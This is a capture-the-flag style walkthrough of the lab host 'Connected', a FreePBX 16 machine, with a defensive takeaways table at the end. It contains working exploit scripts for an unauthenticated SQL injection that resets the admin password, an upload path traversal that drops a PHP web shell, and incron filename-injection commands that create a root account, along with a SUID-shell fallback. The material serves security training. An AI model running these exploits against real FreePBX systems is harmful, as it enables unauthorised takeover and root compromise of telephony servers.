# Connected

**Target:** `10.129.245.100` | **Attacker:** `10.10.17.155` | **Hostname:** `connected.htb` | **OS:** Linux (CentOS 7)

## Executive Summary

Connected is an easy Linux target built around a FreePBX 16 telephony administration stack. Only SSH, HTTP, and HTTPS answer, and no credentials are provided at the start. The Endpoint Manager module ships an unauthenticated, stacked-query SQL injection in its ajax router, and because FreePBX stores the administrator password as an unsalted SHA1 hash in the `ampusers` table, that single injection rewrites the admin credential and opens the console.

From the authenticated console the Endpoint Manager firmware upload handler constructs its destination path from the `fwbrand` field without neutralising directory traversal, so a crafted brand escapes the staging directory and writes a PHP file into the web root. That gives a web shell as `asterisk` (uid 999). Asterisk owns the incron spool directory watched by the root-run `sysadmin_manager` hook service, and that service screens hook parameters with a denylist that omits the pipe character. A trigger file named `core.logrotate.x|<command>` therefore runs the command as root, and the uid-0 account created this way logs in over SSH to read both flags.

**State:** FreePBX 16.0.40.7 with endpoint module 16.0.86.6 on CentOS 7 (Apache 2.4.6, OpenSSL 1.0.2k-fips, PHP 7.4.16); services limited to 22, 80, and 443; no starting credentials. Flags live at `/home/asterisk/user.txt` and `/root/root.txt` and are redacted here as `<USER_FLAG_REDACTED>` and `<ROOT_FLAG_REDACTED>`.

## Background

FreePBX is a web front end that manages an Asterisk PBX, and on this host it is packaged the way a real appliance would build it: a large PHP application under `/var/www/html/admin`, a MariaDB back end, and a set of privileged helper scripts that run as root to perform system-level work the web user cannot. The `sysadmin` and `endpoint` commercial modules are the interesting part, because they sit on the boundary between the web application and the operating system.

Connected chains three separate boundary failures. The first is a web-reachable query that trusts a request parameter and permits stacked statements, which is enough to corrupt the credential store. The second is an upload handler that trusts a form field as a filesystem path. The third is a root hook service that treats a filename as a parameter and validates it against a denylist rather than an allowlist. None of the three needs a memory-safety bug; each is a trust decision made in the wrong direction.

```mermaid
flowchart TD
    A["Nmap: 22/80/443<br/>FreePBX 16.0.40.7"] --> B["/admin/ajax.php<br/>403 without a Referer"]
    B --> C["endpoint module SQLi<br/>freepbxuser@localhost"]
    C --> D["UPDATE ampusers<br/>admin SHA1 -> Pwn3d2026!"]
    D --> E["Authenticated console<br/>HTTPS 443"]
    E --> F["upload_cust_fw<br/>fwbrand ../../.. traversal"]
    F --> G["Web shell as asterisk<br/>uid=999"]
    G --> H["/etc/incron.d<br/>sysadmin_manager $#"]
    H --> I["Parameter denylist<br/>misses the pipe"]
    I --> J["core.logrotate.x|cmd<br/>runs as root"]
    J --> K["uid-0 account pwned<br/>SSH password login"]
    K --> L["user.txt + root.txt"]
```

## Contents

1. Reconnaissance
2. The Endpoint Manager ajax router
3. Unauthenticated SQL injection and the admin reset
4. Authenticated upload to a web shell
5. Incron and the sysadmin hook service
6. Filename injection to uid 0
7. Root and the flags
8. What I learned
9. Defensive Takeaways

## 1. Reconnaissance

I started with a full TCP sweep of `10.129.245.100`, which took a little over four minutes because the host firewall silently drops almost everything.

```bash
nmap --privileged -Pn -p- -T4 -oA recon/nmap_all $IP
```

```
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
443/tcp open  https
```

Not shown, 65532 filtered ports. Three services is a small surface, but the banner on port 80 tells you where the weight sits.

```bash
curl -sI http://connected.htb/ | head -n 8
```

```
HTTP/1.1 302 Found
Server: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
Location: /admin
Content-Type: text/html; charset=UTF-8
```

The root of the site redirects to `/admin`, and the server header names CentOS 7, PHP 7.4.16, and an old OpenSSL. Following the redirect chain lands on a FreePBX login page.

```bash
curl -skI https://connected.htb/admin | head -n 3
curl -sk https://connected.htb/admin/ | grep -o 'load_version=[0-9.]*' | head -n 1
```

```
HTTP/1.1 301 Moved Permanently
Location: https://connected.htb/admin/

load_version=16.0.40.7
```

![Nmap full port scan, server banner, and FreePBX version](../.gitbook/assets/01_recon_ports.png)

_Terminal: the three open ports, the CentOS 7 and PHP 7.4.16 server banner, and the FreePBX 16.0.40.7 asset version._

> **Note:** HTB issues a fresh address per deployment, so `10.129.245.100` is the address this run was performed against. Substitute your own instance value in every command below.

The asset cache-buster in the page markup reports FreePBX `16.0.40.7`, which is a 16-branch release. Both port 80 and port 443 serve the same application, so I mapped the hostname and set variables for the rest of the run.

```bash
export IP=10.129.245.100
export LHOST=10.10.17.155
export HOST=connected.htb
echo "$IP $HOST" | sudo tee -a /etc/hosts
```

The login page is a stock FreePBX sign-in, and the application exposes a single ajax router under `/admin` that every module funnels through.

## 2. The Endpoint Manager ajax router

FreePBX routes module actions through `/admin/ajax.php`, which takes a `module`, a `command`, and command-specific arguments. The Endpoint Manager (the `endpoint` commercial module) is one of the modules that registers handlers there, and its `model` command renders model data from the telephony provisioning tables.

The first request to that router does not get far:

```bash
curl -sk "https://connected.htb/admin/ajax.php?module=endpoint&command=model&template=x&model=model&brand=abc"
```

```
{"error":"ajaxRequest declined - Referrer"}
```

The router enforces a referrer check before it dispatches anything, and a bare request with no `Referer` header is rejected outright. Adding a same-origin referrer satisfies the check, which is the kind of gate that stops an accident but not an attacker.

```bash
curl -sk -H "Referer: https://connected.htb/admin/config.php" \
  "https://connected.htb/admin/ajax.php?module=endpoint&command=model&template=x&model=model&brand=abc"
```

```
{"error":"Not Authenticated"}
```

That response is the useful one. The router answered with an authentication complaint rather than a permissions or signature error, which places the module handler ahead of the session check in the dispatch order. A module handler that runs before authentication, on a parameter the caller controls, deserves a closer look.

There is also a module-naming trap here. Passing the short name `endpoint` fails outright, and the router explains why:

```
Attempted to load Endpoint\ajax with a hint of
/var/www/html/admin/modules/endpoint\ajax/Endpoint\ajax.class.php and it didn't exist
```

The handler expects the fully qualified class path `FreePBX\modules\endpoint\ajax`. Once the correct value is supplied, the dispatcher finds the `endpoint` handler and the request reaches the model query.

> **Tip:** When a FreePBX module responds with `Attempted to load <Name> with a hint of ... and it didn't exist`, the router is echoing the module key it built from your input. The expected form for endpoint handlers is `FreePBX\modules\<module>\ajax`.

## 3. Unauthenticated SQL injection and the admin reset

The `brand` argument is concatenated into the query that the `model` command runs. I probed it with an `EXTRACTVALUE` error, which surfaces a value inside a deliberate XPath syntax error, and wrapped the whole thing in a Python helper so the quoting never has to survive a shell.

```bash
cat << 'EOF' > sqli_confirm.py
#!/usr/bin/env python3
import requests, urllib3
urllib3.disable_warnings()

BASE = "https://connected.htb"
AJAX = f"{BASE}/admin/ajax.php"
MOD  = r"FreePBX\modules\endpoint\ajax"

s = requests.Session()
s.verify = False
s.headers.update({"User-Agent": "Mozilla/5.0",
                  "Referer": f"{BASE}/admin/config.php"})

def inject(payload):
    params = {"module": MOD, "command": "model", "template": "x",
              "model": "model", "brand": payload}
    r = s.get(AJAX, params=params, timeout=60)
    return r.status_code, r.text

code, body = inject("x' AND EXTRACTVALUE(1,CONCAT('~',(SELECT USER()),'~'))-- -")
print(code, body)
EOF
python3 sqli_confirm.py
```

```
500 {"error":{"type":"Exception","message":"SQLSTATE[HY000]: General error: 1105
XPATH syntax error: '~freepbxuser@localhost~'::","file":"\/var\/www\/html\/admin\/libraries\/utility.functions.php","line":123}}
```

![Ajax router referrer rejection and EXTRACTVALUE error leaking the database user](../.gitbook/assets/02_sqli_confirm.png)

_Terminal: the router rejects a bare request with ajaxRequest declined - Referrer, then the brand probe surfaces freepbxuser@localhost through an EXTRACTVALUE error._

The error discloses the database account, `freepbxuser@localhost`, and confirms the parameter reaches the query with no authentication in front of it. The handler is an INSERT-select style model write, and the MySQL driver used by FreePBX accepts stacked statements, so the injection is not limited to a single SELECT. That opens the `ampusers` table, which holds the FreePBX administrator accounts. Enumerating its columns through the same error channel shows the credential column:

```
~username,email,extension,passwo
```

The truncated list is enough to identify `username` and `password_sha1`. FreePBX stores the administrator password as a bare, unsalted SHA1 hash in that column, so an UPDATE that sets it to `SHA1()` of a chosen password replaces the credential outright. No cracking, no reset email, no session token.

```bash
cat << 'EOF' > sqli_reset.py
#!/usr/bin/env python3
import requests, urllib3
urllib3.disable_warnings()

BASE = "https://connected.htb"
AJAX = f"{BASE}/admin/ajax.php"
MOD  = r"FreePBX\modules\endpoint\ajax"
NEWPW = "Pwn3d2026!"

s = requests.Session()
s.verify = False
s.headers.update({"User-Agent": "Mozilla/5.0",
                  "Referer": f"{BASE}/admin/config.php"})

def inject(payload):
    params = {"module": MOD, "command": "model", "template": "x",
              "model": "model", "brand": payload}
    r = s.get(AJAX, params=params, timeout=60)
    return r.status_code, r.text

# overwrite the administrator hash in place
print(inject("x';UPDATE ampusers SET password_sha1=SHA1('" + NEWPW +
             "') WHERE username='admin';-- -"))

# read it back to confirm
print(inject("x' AND EXTRACTVALUE(1,CONCAT('~',(SELECT CONCAT(username,':',password_sha1) "
             "FROM ampusers WHERE username='admin'),'~'))-- -"))
EOF
python3 sqli_reset.py
```

The UPDATE returns the same `utility.functions.php` exception path, which means the statement executed and the handler then choked on the boolean result of the stacked query:

```
500 {"error":{"type":"Whoops\\Exception\\ErrorException","message":"Trying to access array
offset on value of type bool","file":"\/var\/www\/html\/admin\/modules\/endpoint\/views\/model.php","line":144}}
```

Reading the row back confirms the write landed:

```
500 ... XPATH syntax error: '~admin:a0b93c6b7b5962b0ccc7355a4'
```

The stored hash now begins `a0b93c6b7b5962b0ccc7355a4`, which is the SHA1 of `Pwn3d2026!`:

```bash
printf 'Pwn3d2026!' | sha1sum
```

```
a0b93c6b7b5962b0ccc7355a490a04d8c019192c  -
```

![Stacked UPDATE response and SHA1 verification of the new password](../.gitbook/assets/03_sqli_reset.png)

_Terminal: the stacked UPDATE returns a handler error while the read-back shows the new SHA1, which matches the sha1sum of the chosen password._

The administrator password has been replaced without ever authenticating.

> **Note:** The third argument to the helper was unnecessary. The reset worked against the existing `admin` row, so the fallback INSERT of a fresh `pwnadmin` account was never needed. The column prefix `username,email,extension,passwo` matches the real table, so that path was available had the UPDATE matched nothing.

Signing in is a normal POST to `/admin/config.php` with the `username`, `password`, and `login` fields, and the only wrinkle is latency. A first attempt with a twenty-second timeout failed with a read timeout even though the credentials were correct, because FreePBX spends roughly a minute on external lookups during login that time out on an isolated host. Giving it ninety seconds returns the console with no login form in the response body.

```bash
curl -sk -c cookies.txt -b cookies.txt -L --max-time 90 \
  -d 'username=admin&password=Pwn3d2026!&login=1' \
  -w 'status=%{http_code}\n' -o login.html \
  https://connected.htb/admin/config.php
grep -c loginform login.html
```

```
status=200
0
```

![Authenticated FreePBX console login with no login form returned](../.gitbook/assets/04_admin_login.png)

_Terminal: the admin POST returns status=200 with zero occurrences of loginform in the response, confirming an authenticated session._

A `loginform` count of zero means the response is the authenticated interface rather than the sign-in page.

## 4. Authenticated upload to a web shell

With a valid session I looked at the Endpoint Manager's firmware upload handler, `/admin/ajax.php?module=endpoint&command=upload_cust_fw`. The handler accepts a chunked (Dropzone) multipart upload and stages the file under `/tftpboot/customfw/`, but the destination directory is built from the `fwbrand` form field, and that field is never checked for traversal. A value beginning with `../../../` walks out of the staging directory and lands wherever the web user can write.

The handler stages into `/tftpboot/customfw/<brand>/`, so escaping to the web root needs three levels and then the path to `/var/www/html`. I generated a random directory and file name so the shell path would not collide with anything, and reused the session cookie from the login.

```bash
cat << 'EOF' > upload_shell.py
#!/usr/bin/env python3
import random, string, uuid, requests, urllib3
urllib3.disable_warnings()

BASE = "https://connected.htb"
AJAX = f"{BASE}/admin/ajax.php"
COOKIE = "PHPSESSID=<paste-your-session-id>; lang=en_US"

rnd = lambda n=8: "".join(random.choice(string.ascii_lowercase) for _ in range(n))
d = rnd()            # web root subdirectory
f = rnd() + ".php"   # web shell filename

body = "<?php system($_REQUEST['cmd']); ?>"

r = requests.post(
    f"{AJAX}?module=endpoint&command=upload_cust_fw",
    headers={"Cookie": COOKIE, "Referer": f"{BASE}/admin/config.php",
             "User-Agent": "Mozilla/5.0"},
    data={
        "dzuuid": str(uuid.uuid4()),
        "dzchunkindex": "0",
        "dztotalfilesize": str(len(body)),
        "dzchunksize": "2000000",
        "dztotalchunkcount": "1",
        "dzchunkbyteoffset": "0",
        "fwbrand": f"../../../var/www/html/{d}",
        "fwmodel": "1",
        "fwversion": "1",
    },
    files={"file": (f, body, "application/octet-stream")},
    verify=False, timeout=120, allow_redirects=False)
print(r.status_code, r.text[:300])
print(f"shell: {BASE}/{d}/{f}")
EOF
python3 upload_shell.py
```

```
500 {"error":{"type":"Whoops\\Exception\\ErrorException","message":"unlink(\/tftpboot\/customfw\/..\/..\/..\/var\/www\/html\/xttrqdvw\/avshvyvc.php0): No such file or directory","file":"\/var\/www\/html\/admin\/modules\/endpoint\/EndpointCustomFw.class.php","line":166}}

shell: https://connected.htb/xttrqdvw/avshvyvc.php
```

> **Warning:** The handler answers HTTP 500 on a successful upload. The error is a failed `unlink` of a temporary staging path after the file has already been moved into place, so a 500 here does not mean the write failed. Judge success by requesting the file, not by the status code.

The upload wrote `/var/www/html/xttrqdvw/avshvyvc.php`, and the traversal payload appears verbatim in the error, which confirms the path the handler built:

```bash
curl -sk --get --data-urlencode 'cmd=id' \
  'https://connected.htb/xttrqdvw/avshvyvc.php'
```

```
uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)
```

![Firmware upload traversal error and web shell running as asterisk](../.gitbook/assets/05_upload_webshell.png)

_Terminal: the upload answers HTTP 500 while the traversal path appears verbatim in the error, and the dropped shell returns uid=999(asterisk)._

A web shell as the `asterisk` account, which is the account the whole PBX runs under. The Endpoint Manager's self-reported version is easy to read from here for the record:

```bash
ws 'fwconsole ma list 2>/dev/null | grep -i endpoint'
```

```
| endpoint | 16.0.86.6 | Enabled | Commercial | Sangoma |
```

I wrapped the shell in a tiny helper so later commands stayed readable, and it becomes the workhorse for the rest of the chain.

```bash
SH='https://connected.htb/xttrqdvw/avshvyvc.php'
ws() { curl -s --get --data-urlencode "cmd=$1" "$SH"; }
ws 'cat /etc/passwd | grep -i asterisk'
```

## 5. Incron and the sysadmin hook service

A web shell as the PBX service account is interesting because the commercial `sysadmin` module uses `incrond` to trigger privileged helper scripts. incron watches directories and runs a configured command when a file event fires, and the helper command here is launched by the incron daemon, which runs as root.

```bash
ws 'cat /etc/incron.d/*'
```

```
/var/spool/asterisk/sysadmin/vpnget IN_CLOSE_WRITE /usr/sbin/sysadmin_openvpn -d
/var/spool/asterisk/sysadmin/intrusion_detection_stop IN_CLOSE_WRITE /etc/init.d/fail2ban stop
/var/spool/asterisk/sysadmin/update_system_cron IN_CLOSE_WRITE /usr/sbin/sysadmin_update_set_cron
/var/spool/asterisk/sysadmin/portmgmt_setup IN_CLOSE_WRITE /usr/sbin/sysadmin_portmgmt
/var/spool/asterisk/sysadmin/wanrouter_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_wanrouter_restart
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
/usr/local/asterisk/ha_trigger IN_CLOSE_WRITE /usr/sbin/sysadmin_ha
/usr/local/asterisk/incron IN_CLOSE_WRITE /usr/bin/sysadmin_manager --local $#

/var/spool/asterisk/incron IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#
```

The last line is the one that matters. Every file modification inside `/var/spool/asterisk/incron` calls `/usr/bin/sysadmin_manager` with `$#`, which incron substitutes with the name of the file that changed. The asterisk service account needs to write that directory for the hook design to work at all, and it can:

```bash
ws 'ls -ld /var/spool/asterisk/incron'
```

```
drwxrwxr-x. 2 asterisk asterisk 6 Nov 30  2025 /var/spool/asterisk/incron
```

![incron rules, spool directory permissions, and endpoint module version](../.gitbook/assets/06_incron_rules.png)

_Terminal: the incron rule that runs sysadmin\_manager for the spool directory, the directory's asterisk ownership, and the endpoint module version._

The directory is owned by `asterisk:asterisk` with group write, and the web shell already runs as `asterisk`, so any filename written there becomes the argument to a root-run program. That is the whole primitive, and the only question left is what `sysadmin_manager` does with the argument. It is a 209-line PHP script, deliberately left unencoded (its own header says so) to help security research.

Tracing the argument handling:

```bash
ws 'grep -nE "preg_match|argv|system|exec" /usr/bin/sysadmin_manager'
```

```
59:if (!isset($argv[1])) {
64:if ($argv[1] == "--local") {
65:    $request = $argv[2];
68:    $request = $argv[1];
72:syslog(LOG_DEBUG, "sysadmin hook started - ".json_encode($argv));
86:if (!preg_match('/^(\w+)_([\w-]+)$/', $request, $parts)) {
88:    if (!preg_match('/^([\w_]+)\.([\w-]+)(?:\.(.+))?$/', $request, $parts)) {
190:if (preg_match('/[^\x20-\x7e]/', $params, $out)) {
196:if (preg_match('/[`\'"$><&;]/', $params)) {
197:    syslog(LOG_ERR, "Detected invalid char in params...");
```

![sysadmin\_manager parameter denylist and the running incron daemon](../.gitbook/assets/07_sysadmin_manager.png)

_Terminal: the hook service's filename parser and its parameter denylist, which lists the backtick, quotes, the dollar sign, redirection, and the ampersand but not the pipe, alongside the root-run incron daemon._

The filename is parsed against `^([\w_]+)\.([\w-]+)(?:\.(.+))?$`, which splits it into a module, a hook, and an optional parameter list. So `core.logrotate.x` is read as module `core`, hook `logrotate`, params `x`. The script then checks that the module carries a valid GPG signature, that the signature is from a whitelisted key, and that the hook file's SHA256 matches the signature file, before it executes the hook.

The parameter screening is two `preg_match` calls. The first rejects anything outside printable ASCII. The second is the "Extra double sanity check":

```php
if (preg_match('/[`\'"$><&;]/', $params)) {
    syslog(LOG_ERR, "Detected invalid char in params. You must use base64 to pass unusual chars to a hook.");
    exit;
}
```

That is a denylist, and it blocks backticks, quotes, `$`, redirection, backgrounding, and command chaining. It does not list the pipe. The final line of the script is what makes the omission fatal:

```php
syslog(LOG_DEBUG, "Security check passed. Running '$hookfile $params'");
system("$hookfile $params");
```

The hook path and the caller-supplied parameters are interpolated into a single string and handed to `system()`. With only the pipe available, the parameter can no longer chain commands with `;`, but it can turn the hook invocation into a pipeline, and the command on the right-hand side of that pipe runs as root.

`core.logrotate` is a real signed hook, so the signature and hash checks pass and the hook file exists and is executable:

```bash
ws 'ls -l /var/www/html/admin/modules/core/hooks/logrotate'
ws 'grep -c "hooks/logrotate" /var/www/html/admin/modules/core/module.sig'
ws 'ps -ef | grep incron | grep -v grep'
```

```
-rwxr-xr-x. 1 asterisk asterisk 670 Nov  2  2023 /var/www/html/admin/modules/core/hooks/logrotate
1
root 761 1 0 21:03 ? 00:00:00 /usr/sbin/incrond
```

> **Important:** The validation that matters is the signature, not the caller. Any authenticated or unauthenticated principal that can place a file in the watched directory inherits the signature trust the service extends to the module, because the parameters are the only part of the request the attacker controls, and the parameters are screened with a denylist.

## 6. Filename injection to uid 0

The payload is the filename itself. A file called `core.logrotate.x|useradd -o -u 0 -g 0 -M pwned` parses as module `core`, hook `logrotate`, params `x|useradd -o -u 0 -g 0 -M pwned`. The params survive both `preg_match` checks (`|` is not in the denylist), and the script runs:

```
/etc/.../core/hooks/logrotate x|useradd -o -u 0 -g 0 -M pwned
```

The shell sees a pipeline, and `useradd` executes as root. `-o` allows a duplicate uid, `-u 0 -g 0` targets root, and `-M` skips the home directory, which keeps the payload free of slashes that a filename cannot contain.

```bash
ws "printf '' > '/var/spool/asterisk/incron/core.logrotate.x|useradd -o -u 0 -g 0 -M pwned'"
sleep 3
ws 'grep pwned /etc/passwd'
```

```
pwned:x:0:0::/home/pwned:/bin/bash
```

The directory was empty again on the next listing, because `sysadmin_manager` unlinks the trigger file as part of its normal operation. The account exists with uid 0 and gid 0. The same technique sets a password, this time piping the hook output into `chpasswd` rather than `useradd`:

```bash
ws "printf '' > '/var/spool/asterisk/incron/core.logrotate.x|echo pwned:Pwn3d2026!|chpasswd'"
sleep 3
ws 'id pwned'
```

```
uid=0(root) gid=0(root) groups=0(root)
```

![uid-0 account created through the incron filename injection](../.gitbook/assets/08_uid0_user.png)

_Terminal: the two trigger files create pwned with uid 0 and gid 0 and then set its password, confirmed by id._

> **Note:** A `grep pwned /etc/shadow` through the web shell returns nothing, because the shell runs as `asterisk` and cannot read `/etc/shadow`. The password write has to be confirmed from an account that can read the file, which is the next step.

> **Tip:** If the trigger files had not fired, the documented fallback is the DAHDI path: append `cp /bin/bash /home/asterisk/rootbash` and `chmod 6777 /home/asterisk/rootbash` to `/etc/dahdi/init.conf`, then touch `/var/spool/asterisk/sysadmin/dahdi_restart` and run the copied SUID shell. It was not needed here, but the `dahdi_restart` rule in `/etc/incron.d` is the reason that path exists.

## 7. Root and the flags

The new account has a password, and sshd permits password authentication on this host, so there was no need to build a reverse shell from the web shell. A single SSH command as `pwned` returns uid 0 directly.

```bash
sshpass -p 'Pwn3d2026!' ssh -o StrictHostKeyChecking=no \
  -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  pwned@connected.htb 'id; cat /root/root.txt'
```

```
uid=0(root) gid=0(root) groups=0(root)
<ROOT_FLAG_REDACTED>
```

The same session reads the shadow entry to confirm the password was really written, and reads the user flag that the PBX service account owns:

```bash
sshpass -p 'Pwn3d2026!' ssh -o StrictHostKeyChecking=no \
  pwned@connected.htb 'grep pwned /etc/shadow; cat /home/asterisk/user.txt'
```

```
pwned:$1$Sw7l//kk$mivn0Gt.kXT32D0tFZ96e.:20819:0:99999:7:::
<USER_FLAG_REDACTED>
```

![Root SSH session reading both flags](../.gitbook/assets/09_root_flags.png)

_Terminal: the uid-0 account authenticates over SSH and reads the root and user flags, both redacted._

The `$1$` prefix on that hash is the crypt(3) MD5 scheme, and the account is a real root account rather than a shared session, so `id` reports `uid=0(root)` without any elevation step. Both flags are collected.

**User flag:** `<USER_FLAG_REDACTED>`

**Root flag:** `<ROOT_FLAG_REDACTED>`

## 8. What I learned

The referrer check on the ajax router is the kind of control that looks like security and behaves like a speed bump. It rejected my first request with `ajaxRequest declined - Referrer`, but a single header that any browser or script can set satisfied it, and the handler behind it then answered an authentication error rather than refusing the request. The real defect was the dispatch order: the module handler executed, and its query ran, before any session check.

FreePBX storing the administrator password as an unsalted SHA1 hash turned a read-only SQL injection into instant account takeover. If the hash had been bcrypt or Argon2, the injection would still have leaked data but would not have handed over the console without a crack. The credential storage choice was as important as the injection itself.

Endpoint Manager's `upload_cust_fw` handler is worth remembering for the shape of its failure. The traversal is written into the error message verbatim, and the handler returns HTTP 500 on success. Reading the response body instead of trusting the status code is what confirmed the write.

The `sysadmin_manager` script is the clearest example of the whole engagement. It performs an elaborate trust ceremony: GPG signature verification against a whitelist, SHA256 hash comparison of the hook file, and a printable-ASCII parameter check. Then it screens the one piece of attacker-controlled data with a denylist that forgets a single metacharacter and interpolates it into `system()`. A well-guarded pipeline with an unguarded pipe.

## 9. Defensive Takeaways

| Weakness                                                                                                                                                                                     | Mitigation                                                                                                                                                                                              |
| -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| The `/admin/ajax.php` router gates dispatch on a `Referer` header and runs module handlers before the session check                                                                          | Enforce authentication before dispatch, and treat a referrer header as a client-side hint rather than an access control                                                                                 |
| The Endpoint Manager `model` command concatenates the `brand` parameter into SQL and the driver accepts stacked statements                                                                   | Parameterise every query, disable multi-statement execution in the database driver, and run the application database account without DDL or write rights to authentication tables                       |
| FreePBX stores `ampusers.password_sha1` as an unsalted SHA1 hash that any SQL write can replace                                                                                              | Migrate to a memory-hard password hash (bcrypt, Argon2id), and restrict write access to the authentication table to the application's own credential workflow                                           |
| The `upload_cust_fw` handler builds its destination from the unsanitised `fwbrand` field                                                                                                     | Resolve upload destinations against a fixed staging root, reject any path containing `..` or an absolute prefix, and generate the stored filename server-side                                           |
| The web root is writable by the PBX service account, so an uploaded `.php` file executes                                                                                                     | Store uploads outside the document root, serve them through a non-executing handler, and disable PHP execution in any writable directory                                                                |
| `/var/spool/asterisk/incron` is group-writable by `asterisk`, the same account that runs the web application                                                                                 | Restrict the spool directory to the incron daemon and a dedicated hook account, and grant the web user no write path to it                                                                              |
| `sysadmin_manager` screens hook parameters with a denylist that covers quotes, the dollar sign, redirection, and command chaining but omits the pipe, then interpolates them into `system()` | Validate parameters with an allowlist of known values per hook, and never pass attacker-influenced data through a shell; use `escapeshellarg()` or an argv-style call                                   |
| A hook filename is treated as a parameter even though the filename is attacker-chosen, and the signature check authenticates the module rather than the caller                               | Separate the hook identity from caller-supplied data, pass parameters through a typed channel, and audit who can write to the trigger directory                                                         |
| The uid-0 `pwned` account created by the pipeline can log in over SSH with a password                                                                                                        | Prohibit password authentication for uid-0 accounts, and monitor `useradd`, `chpasswd`, and `/etc/passwd` and `/etc/shadow` changes for accounts that are not part of an approved provisioning workflow |

***

_Syntropy Security Field Manual_
